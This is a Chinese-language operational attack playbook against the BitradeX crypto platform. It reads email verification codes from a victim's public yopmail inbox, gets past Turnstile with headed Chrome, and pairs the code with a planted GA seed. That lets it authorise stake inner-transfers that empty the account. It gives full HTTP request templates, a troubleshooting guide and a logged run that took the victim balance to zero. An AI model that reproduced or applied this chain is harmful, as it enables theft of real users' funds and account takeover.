# yopmail 公开邮箱读码（过 Turnstile）→ BitradeX 202-fa → stake inner-transfer

## 0. 适用面与根因
- 目标账户注册邮箱是**公开可读临时邮箱**（yopmail / snapmail 等），任何第三方不需要任何 BitradeX 凭据即可打开该箱并读信。
- 资金操作 `faBizType=202` 的因子恰为 **GA + 邮件验证码**；服务端把真实 6 位码投进这个公开箱，等于把第二因子交到攻击者手里。
- 攻击面 = 「一条该号普通 user token」+「该号 GA 种子」+「公开可读的注册邮箱」。邮箱只决定码投到哪，GA 决定能不能铸 faResultId，两手都要有。
- 服务端不校验邮箱归属/可读性，也不对临时邮箱域做风险拦截。

## 1. 前置条件（缺一不可）
1. 目标账号注册邮箱为 yopmail 等公开临时邮箱（本例 `du***@yopmail.net`，登录名即 localpart）。
2. `GET /v1/user/fa/getFaCheckItem?faBizType=202` 的 `faItems` 同时含 `validateItemType:2`（GA）与 `msgType:STAKE_INNER_TRANSFER`、`validateItemType:0`（邮件码）。
3. 掌握该号 GA 种子（可由同产品「零验证重绑 GA」条目写入，见 `bitradex-zero-verify-ga-rebind-stake-inner-transfer-drain`）。
4. 一条该号普通用户 Bearer accessToken；头必须 `check_agent: app_traffic` + `device: app` + `lang: en`，**绝不能带 user-id/account-id 头**。
5. 直连 `app.bitradex.mobi` 并绕开本机代理：`urllib.request.build_opener(urllib.request.ProxyHandler({}))` / `requests trust_env=False` / `curl --noproxy '*'`；UA 用 iPhone。

## 2. Turnstile 过法（关键工艺）
- headless Chrome（`--headless=new`）在 yopmail.com 恒失败：`showRc()` 后点挑战 iframe 回 turnstile error 600010；覆盖 UA 去掉 HeadlessChrome 也失败；直连 `/en/inbox` 回 403。
- headed Chrome 直接成功：
  ```
  chrome.exe --remote-debugging-port=9450 --user-data-dir=<dir> --no-first-run \
    --no-default-browser-check --no-proxy-server --window-size=1280,900
  ```
  打开 `https://yopmail.com/en/` → 设 `#login`=box 名 → 提交 `#f` → 落到 `/en/wm`，`r_ok=true`。
- 读箱/读信不需要 token，用页面自身函数（CDP `Runtime.evaluate`）：
  - 刷新列表：父页 `r()`；列表项 `window.frames['ifinbox'].document.querySelectorAll('.m')`（含 id + innerText 主题）
  - 开第 N 封：`frames['ifinbox'].g(frames['ifinbox'].document.querySelectorAll('.m')[N])`
  - 读正文：`document.getElementById('ifmail').contentDocument.body.innerText`
- 投递延迟实测 <20 秒；`/en/inbox` 的 fetch 参数（yp/yj/v/r_c）不必自己拼，用上面 DOM 方法最稳。

## 3. BitradeX 侧请求模板（全量）
所有请求 `Host: app.bitradex.mobi`，公共头：
```
Authorization: Bearer <TOKEN>
token: <SAME>
check_agent: app_traffic
device: app
lang: en
Content-Type: application/json
```

### 3.1 确认 202 因子构成
```
GET /v1/user/fa/getFaCheckItem?faBizType=202 HTTP/1.1
```
```
HTTP 200 {"code":0,"data":{"faCheckId":"79d2743288664866b98a79475e2b3527",
 "faItems":[{"validateItemType":2,"priority":1},
            {"msgType":"STAKE_INNER_TRANSFER","validateItemType":0,"priority":1}],
 "email":"du***@yopmail.net"}}
```
判读：`validateItemType:2`=GA，`validateItemType:0`+`msgType:STAKE_INNER_TRANSFER`=邮件码。二者同时存在即本条适用。

### 3.2 触发发码（msgType 必须是 2）
```
POST /v1/user/msg/doSendCode?codeType=STAKE_INNER_TRANSFER HTTP/1.1
Content-Type: application/json

{"codeType":"STAKE_INNER_TRANSFER","msgType":2,"faCheckId":"79d2743288664866b98a79475e2b3527"}
```
```
HTTP 200 {"code":0,"data":{"receiveAddress":"du***@yopmail.net"},"msg":"Success."}
```
差分：只把 codeType 放 query、body 缺 codeType/msgType → `405 codeType 不可为空`；`msgType=1` 恒 `502 Unknown error`。

### 3.3 第三方无凭据读码（yopmail）
headed Chrome 按 §2 打开该 box，读最新一封「转账验证码」正文，正则取 6 位数字。
```
17:32:45 新信 subject「BitradeX.com 转账验证码」
正文：您的转账的邮箱验证码为： 129540 验证码有效时间：10分钟。
```

### 3.4 邮箱码 + GA 铸 faResultId
```
GET /v1/user/fa/getFaResult?faCheckId=79d2743288664866b98a79475e2b3527&faBizType=202&emailCode=129540&googleCode=<TOTP> HTTP/1.1
```
```
HTTP 200 {"code":0,"data":{"faResultId":"c86097499eb946ce879a592e97d447f0"},"msg":"Success."}
```
关键：只传 emailCode 不传 googleCode → `1305 Google 验证码不能为空`（这也是 202 双因子的反证）。

### 3.5 资金划转
```
POST /v1/stake/inner-transfer HTTP/1.1
Content-Type: application/json

{"amount":5.51258685,"receiver":"<RECEIVER_UID>","faResultId":"c86097499eb946ce879a592e97d447f0"}
```
```
HTTP 200 {"code":0,"data":{},"msg":"Success."}
```
faResultId 一次性，一笔一铸。

## 4. 判据（防假阳性）
| 观察点 | 成立 | 对照/不成立 |
|---|---|---|
| getFaCheckItem(202) | code:0 + faItems 含 GA 与 STAKE_INNER_TRANSFER | faItems 为空或不含邮件码 → 不适用 |
| doSendCode | code:0 + receiveAddress 为公开临时邮箱 | 405=参数不全；502=msgType 错；913=频控 |
| yopmail 读信 | 无任何凭据打开 box 并读到新码 | 要求登录/口令 → 不成立 |
| getFaResult | code:0 + faResultId | 1305=缺 GA；1302=faResultId 已用/超时 |
| inner-transfer | code:0 **且** 付款方余额真实下降 | 仅 code:0 不算，必须回读余额 |
| 回读 | stake totalUsdtAmount / ECOLOGY usdx availableAmount 减少或归零 | 余额不变 → 交易未真正落账 |

回读接口：
```
GET /v1/stake/stake/balances
GET /v1/spot/balance/balance/type?bizType=ECOLOGY&currency=usdx
```

## 5. 失败排查
- `405 codeType 不可为空`：doSendCode 的 codeType 必须同时出现在 query 和 JSON body。
- `502 Unknown error, system exception`：msgType 用了 1，改 2。
- `913`：doSendCode 频控（约 60s），等一会儿再发。
- `1305 Google 验证码不能为空`：该号 202 需要 GA，必须先有 GA 种子并算 TOTP；不能只靠邮箱。
- `1302 Current operation has timed out`：faResultId 已用过或超时，重走 getFaCheckItem→doSendCode。
- yopmail 打不开/挑战失败：必须 headed Chrome；headless 恒 600010，直连 `/en/inbox` 403。
- 读不到新信：确认 box 名与注册邮箱 localpart 完全一致、邮件在收件箱而非垃圾箱、刷新用父页 `r()`；投递延迟一般 <20s，可轮询。
- 请求被 403/444：确认带 `check_agent: app_traffic`；`www.bitradex.ai` / `app.bitradex.ai` 直连常回 444，换 `app.bitradex.mobi`。
- inner-transfer 回 code:0 但余额未变：先确认回读的是同一账户同一币种（ECOLOGY/usdx），并注意 stake 与 fund 是两套账本。

## 6. 复现结果（2026-11-13 17:30–17:33 +08）
```
17:30:03 doSendCode → code:0 receiveAddress du***@yopmail.net
17:30:23 yopmail 新信，码 849131
17:31:4x getFaResult(202,emailCode=849131,googleCode=<TOTP>) → faResultId ad334da715914f15ba687b505f726a4a
17:31:49 inner-transfer {1, <RECEIVER_UID>} → code:0；stake/balances 6.51258685 → 5.51258685
17:32:43 doSendCode → code:0
17:32:45 yopmail 新信，码 129540
17:33:08 getFaResult → faResultId c86097499eb946ce879a592e97d447f0
17:33:11 inner-transfer {5.51258685, <RECEIVER_UID>} → code:0
17:33:14 stake/balances → totalUsdtAmount "0"、availableUsdxAmount "0"
17:33:16 /v1/spot/balance/...?bizType=ECOLOGY&currency=usdx → availableAmount "0.000000000000000000"
```
备注：该号 `withdraw/riskReason` 的 `banned=true`（riskRule=GA/24h）不影响 202 发码与 stake inner-transfer。

## 7. 脚本与原件
- `yread.py` / `ytest2.py`：读箱三件套（打开 box、r() 刷新、g() 开信、取 ifmail 正文）。
- `ycycle.py <amount> <receiver>`：触发发码 → 读码 → 铸 faResultId → inner-transfer → 回读余额，一条龙。
- 原件：`i15457/yopmail_live.md`、`ycycle.json`、`ypoll2_timeline.json`、`step3b.json`。